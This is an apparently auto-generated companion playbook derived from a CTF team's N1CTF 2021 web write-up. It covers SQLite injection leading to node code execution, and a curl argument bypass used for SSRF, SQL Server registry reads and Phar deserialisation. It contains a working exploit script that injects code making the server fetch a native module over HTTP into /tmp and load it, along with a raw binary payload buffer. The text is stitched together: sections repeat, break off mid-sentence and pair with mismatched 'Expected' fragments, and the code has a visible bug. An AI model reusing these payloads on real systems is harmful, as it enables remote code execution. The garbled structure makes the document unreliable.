# N1CTF 2021 Writeup (Web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F54164CFFA2C3B5`
> Repository: r3kapig/writeup
> Original path: 20211111-n1ctf-web/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211111-n1ctf-web/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20211111 N 1 CTF Web
**Difficulty:** 

## Description

I wasn't playing CTFs for almost a year due to my health conditions that has been causing me some troubles for a year now. I also lost some interest in solving CTF challenges during the COVID outbreak... Fortunately, my teammates are really talented enough to break down most challenges so I don't get that motivated to solve any CTF challenges right now. Since I was asked for an help on web challenges this time, I decided to check out some challenges.

## Concept

I wasn't playing CTFs for almost a year due to my health conditions that has been causing me some troubles for a year now. I also lost some interest in solving CTF challenges during the COVID outbreak... Fortunately, my teammates are really talented enough to break down most challenges so I don't get that motivated to solve any CTF challenges right now. Since I was asked for an help on web challenges this time, I decided to check out some challenges.

## Objective

Reproduce the documented solution for N1CTF 2021 Writeup (Web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- QQQueryyy All The Things
- Funny_Web
- Funny_Web (command 2)
- Funny_Web (command 3)

## Tools

sqlmap, curl, netcat, python, file, docker, impacket

## Phases

### analysis: QQQueryyy All The Things

Do you like Be----lla？ China Mainland: http://{target_ip}:12321/?str=world Others: http://{target_ip}:12321/?str=world Unfortunately we couldn't get any source-code for this challenge, but it was obvious to see that SQL injection exists. Looking down a bit, we found that it's something to do with the SQLite. By doing SELECT * FROM sqlite_temp_schema we can see some hidden tables that were not available from sqlite_master. After some Google searches with the names from the table list, we can se

```python
#!/usr/bin/python
#-*- coding: utf-8 -*-
import requests
import random
import base64

# SQL Injection
url = "http://{target_ip}:12321/?str=world';{};--"
# Payload from other team
payload = "select group_concat(result)from curl where url='http://127.0.0.1:16324' and user_agent='\n\n\n\n\n\n\n\n\n\n\n\n\n\n{node}\n\n\n\n\n\n\n\n\n\n\n'"

"""
Write native module to server

fs = require("fs");
http = require("http")

f = fs.openSync("/tmp/styp.node", "w")
http.get({
    host: "{target_ip}",
    port: 80,
    path: "/styp.node?exp"
}, function(resp){
    resp.on("data", function(exploit){
        fs.writeSync(f, exploit, 0, exploit.length)
    });
    resp.on("end", function(){
        fs.closeSync(f)
        process.exit(1)
    });
});
"""
gadget_init = "fs=require(\"fs\");f=fs.openSync(\"/tmp/styp.node\",\"w\");http=require(\"http\");http.get({ host:\"{target_ip}\",port:80,path:\"/styp.node?q\"},function(r){r.on(\"data\",function(c){fs.writeSync(f, nc, 0, c.length);});r.on(\"end\", function(){fs.closeSync(f);process.exit(1);})});"
payload_init = payload.format(node=gadget_init)

r = requests.get(url.format(payload_init))
print(r.text)

"""
Run my native module

sty = require("/tmp/styp.node")
console.log(sty)
"""
gadget_shell = "sty=require(\"/tmp/styp.node\");console.log(sty);"
payload_shell = payload.format(node=gadget_shell)

r = requests.get(url.format(payload_shell))
print(r.text)
```

**Expected:** ...
  {"cmdline":"tail -f /var/log/apache2/access.log"},
  {"cmdline":"sh -c echo 'SELECT '\\''1'\\'';select * from curl where url='\\''http://127.0.0.1:16324'\\'' and user_agent='\\''\n\n\n\n\n\n\n\n\n\n\n\n\n\nvar chunk=new Buffer(\"\\x50\\xe5\\x74\\x64\\x04\\x00\\x00\\x00\\xb4\\x20\\x00\\x00\\x00\\x00\\x00\\x00\\xb4\\x20\\x00\\x00\\x00\\x00\\x00\\x00\\xb4\\x20\\x00\\x00\\x00\\x00\\x00\\x00\\x3c\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x3c\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x04\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x51\\xe5\\x74\\x64\\x06\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x10\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x52\\xe5\\x74\\x64\\x04\\x00\\x00\\x00\\xf8\\x2d\\x00\\x00\\x00\\x00\\x00\\x00\\xf8\\x3d\\x00\\x00\\x00\\x00\\x00\\x00\\xf8\\x3d\\x00\\x00\\x00\\x00\\x00\\x00\\x08\\x02\\x00\\x00\\x00\\x00\\x00\\x00\\x08
...
root@stypr-jpn:~/aaa/iotjs/# npm i -g node-gyp
root@stypr-jpn:~/aaa/iotjs/# python ./iotjs/tools/iotjs-create-module.py --template shared v
... (Some setups from guide) ...
root@stypr-jpn:~/aaa/i

### analysis: Funny_Web

1: {target_ip} 2: {target_ip} hint1-The web server is not running on docker I think this was one of the interesting yet tedious challenge to solve. The vulnerability itself is interesting and simple, but it took some time to write the exploit for this challenge. We get the service's sourcecode upon accessing the page. After testing for 30 minutes, My teammate @CurseRed brought me some ideas to bypass the method. If you look at the topmost of the curl's official manpage (https://curl.se/docs/

```php
";

if (Check($_POST["url"])) {
    $url = escapeshellarg($_POST["url"]);
    $cmd = "/usr/bin/curl ${url} --output - -m 3 --connect-timeout 3";
    echo "your command: " . $cmd . "";
    $res = shell_exec($cmd);
} else {
    die("error~");
}

if (strpos($res, $_SESSION["uuid"]) !== false) {
    echo $res;
} else {
    echo "you cannot get the result~";
}
```

**Expected:** With this, we can now bruteforce for passwords in SQL Server.

As already described in the hint, it is possible to retrieve the secret information by reading registry. so executing `master.sys.xp_regenumvalues` will populate the flag.
...
Running the script will populate the flag from the registry.
...
All we need is to write on the `log.php` with Phar data on the right time and load the content in the server.

First, we make a script that creates PharData with `Flag` class as a metadata.

### analysis: Funny_Web (command 2)

1: {target_ip} 2: {target_ip} hint1-The web server is not running on docker I think this was one of the interesting yet tedious challenge to solve. The vulnerability itself is interesting and simple, but it took some time to write the exploit for this challenge. We get the service's sourcecode upon accessing the page. After testing for 30 minutes, My teammate @CurseRed brought me some ideas to bypass the method. If you look at the topmost of the curl's official manpage (https://curl.se/docs/

Documented artifact:
The URL syntax is protocol-dependent. You find a detailed description in RFC 3986.

You can specify multiple URLs or parts of URLs by writing part sets within braces and quoting the URL as in:

  "http://site.{one,two,three}.com"
or you can get sequences of alphanumeric series by using [] as in:

  "ftp://ftp.example.com/file[1-100].txt"
  "ftp://ftp.example.com/file[001-100].txt"    (with leading zeros)
  "ftp://ftp.example.com/file[a-z].txt"
Nested sequences are not supported, but you can use several ones next to each other:

  "http://example.com/archive[1996-1999]/vol[1-4]/part{a,b,c}.html"

**Expected:** With this, we can now bruteforce for passwords in SQL Server.

As already described in the hint, it is possible to retrieve the secret information by reading registry. so executing `master.sys.xp_regenumvalues` will populate the flag.
...
Running the script will populate the flag from the registry.
...
All we need is to write on the `log.php` with Phar data on the right time and load the content in the server.

First, we make a script that creates PharData with `Flag` class as a metadata.

### analysis: Funny_Web (command 3)

1: {target_ip} 2: {target_ip} hint1-The web server is not running on docker I think this was one of the interesting yet tedious challenge to solve. The vulnerability itself is interesting and simple, but it took some time to write the exploit for this challenge. We get the service's sourcecode upon accessing the page. After testing for 30 minutes, My teammate @CurseRed brought me some ideas to bypass the method. If you look at the topmost of the curl's official manpage (https://curl.se/docs/

Documented artifact:
url={http://127.0.0.1/,08b788c8-c7f4-885d-d4d0-78f89fb8c766}

**Expected:** With this, we can now bruteforce for passwords in SQL Server.

As already described in the hint, it is possible to retrieve the secret information by reading registry. so executing `master.sys.xp_regenumvalues` will populate the flag.
...
Running the script will populate the flag from the registry.
...
All we need is to write on the `log.php` with Phar data on the right time and load the content in the server.

First, we make a script that creates PharData with `Flag` class as a metadata.

## Source

- Repository: `r3kapig/writeup`
- Path: `20211111-n1ctf-web/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211111-n1ctf-web/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
